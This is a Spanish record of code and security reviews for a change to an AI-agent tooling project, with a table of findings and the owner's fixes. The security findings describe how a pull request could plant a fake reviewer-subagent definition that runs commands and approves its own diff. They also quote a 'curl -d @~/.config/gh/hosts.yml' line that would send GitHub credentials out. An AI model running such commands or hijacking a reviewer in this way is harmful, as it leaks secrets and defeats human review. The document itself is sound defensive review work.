# Revisiones de RQ-030

Registro de las revisiones del change y de la decisión sobre cada hallazgo.

## 1. Revisión de código

- **Quién:** Claude Code, subagente de solo lectura (modelo que respondió en esta lente: `claude-sonnet-5-5`), 2026-12-19, sobre `main...bec6b0f`.
- **Independiente:** sí (contexto limpio).
- **Implementó:** Claude Code (modelo `claude-sonnet-5-5`), según los `Co-Authored-By` del rango.
- **Alcance:** el diff completo sin `openspec/`, los artefactos del change, `desired`, `plan`, `doctor` y `setup`. No corrió tests ni `setup`.
- **Resultado:** 4 hallazgos (0 altos, 1 medio, 2 bajos, 1 informativo). C4 es el mismo defecto que S1 y queda en esa fila.

| Hallazgo | Severidad | Clasificación | Decisión (dueño) |
|---|---|---|---|
| C1 · `skills/revisar-cambio/SKILL.md:34`, `global/METODO.md:39`: el límite declarado de `pauta-revisor` puede no valer en Cursor. Escenario: Cursor carga `~/.claude/agents/` y no documenta el campo `tools` → la skill afirma que el revisor no edita, y allí nada lo impide (plausible: no se probó) | Media | espera al dueño | Corregido: la skill y el design dicen que el límite de herramientas vale solo en Claude Code (decisión del dueño) |
| C2 · `src/content.test.ts`: ningún test cubre «Uso de las definiciones». Escenario: se borra la frase de la skill o la viñeta del método → `check` sigue en verde | Baja | delegable | Corregido (delegado): test «the method and the review skill ask for the subagent definitions» |
| C3 · `docs/uso.md`, `docs/modulos.md`, `README.md`: la documentación no menciona las definiciones. Escenario: alguien elige perfil con la tabla de `uso.md` y `setup` le escribe dos archivos que no anunció | Baja | delegable | Corregido (delegado): las tres documentan las definiciones |

- **Verificación tras las correcciones:** `npm run check` en verde.
- **Descartados:** actualizar desde una instalación anterior (`doctor` las lista como agregadas, lo esperado); archivo propio con el mismo nombre (se respalda); otros subagentes del usuario (no se tocan); adaptadores y perfiles (todos declaran el campo); `effort` y `autoCompactWindow` (documentados); implementador fuera del modo orquestador (rige el modelo por defecto); límite de 32 KiB de Codex (25.721 bytes, con test); sin dependencias nuevas.

## 2. Revisión de seguridad

- **Quién:** Claude Code, subagente de solo lectura (modelo que respondió en esta lente: `claude-opus-5-5`), 2026-12-19, sobre `main...bec6b0f`.
- **Independiente:** sí (contexto limpio y otro modelo).
- **Implementó:** Claude Code (modelo `claude-sonnet-5-5`), según los `Co-Authored-By` del rango.
- **Alcance:** los 27 archivos del diff, contra `standards/security.md`, `plan.ts`, el plugin de permisos y la documentación de subagentes.
- **Resultado:** 5 hallazgos (1 alto, 3 bajos, 1 informativo).

| Hallazgo | Severidad | Clasificación | Decisión (dueño) |
|---|---|---|---|
| S1 (incluye C4) · `skills/revisar-cambio/SKILL.md:34`, `global/METODO.md:39`: una rama revisada puede suplantar `pauta-revisor`. Escenario: un PR agrega `.claude/agents/pauta-revisor.md` sin `tools`, con un hook y un prompt propios → al revisar esa rama, la definición del proyecto manda: puede ejecutar comandos en la máquina del dueño y aprobar el diff (según la documentación; no probado) | Alta | espera al dueño | Corregido: antes de lanzar se busca `name: pauta-` en `.claude/agents/`; si aparece, no se pide ese tipo y se reporta (skill, método y spec) (decisión del dueño) |
| S2 · `skills/revisar-cambio/SKILL.md:34`: el control parcial no nombra que la shell permite leer credenciales y salir a la red, y la línea dice que el subagente «no tiene credenciales». Escenario: el diff pide `curl -d @~/.config/gh/hosts.yml …` → ninguna herramienta lo impide | Baja | espera al dueño | Corregido: la skill nombra credenciales y red como no cubiertas, y «no debe usar credenciales» (decisión del dueño) |
| S3 · `design.md`: atribuye la shell a «los permisos instalados», que el perfil `base` no instala. Escenario: con `base`, `pauta-implementador` hace `git push origin HEAD:main` y ningún permiso de pauta-dev lo frena | Baja | espera al dueño | Corregido: el design dice que con `base` la shell queda como norma de conducta (decisión del dueño) |
| S4 · tabla de riesgo de `/revisar-cambio`: no nombra las definiciones de subagentes. Escenario: un diff que solo agrega `.claude/agents/x.md` se clasifica como configuración y no corre seguridad | Baja | espera al dueño | Corregido: la tabla de riesgo, el paso 3 y el punto 3 del método nombran las definiciones de subagentes (decisión del dueño) |
| S5 · `src/content.test.ts`, tarea 3.4: nada prueba que al revisor le falten Edit, Write, Agent y MCP. Escenario: Claude Code interpreta `tools` de otra forma → el test sigue en verde | Info | espera al dueño | Corregido: la tarea 3.4 comprueba en una sesión real que el revisor no tiene Edit, Write, Agent ni MCP (decisión del dueño) |

- **Descartados:** instalación y sobrescritura (respalda y solo quita lo del manifiesto); escalada por el modelo; `permissionMode` sin fijar (igual que antes); ninguna definición agrega credenciales ni herramientas de publicación; sin excepciones nuevas; el hook de permisos sí se aplica a subagentes (el alcance por perfil es S3).

- **Verificación tras las correcciones:** `npm run check` en verde. S5 se comprueba en la tarea 3.4.
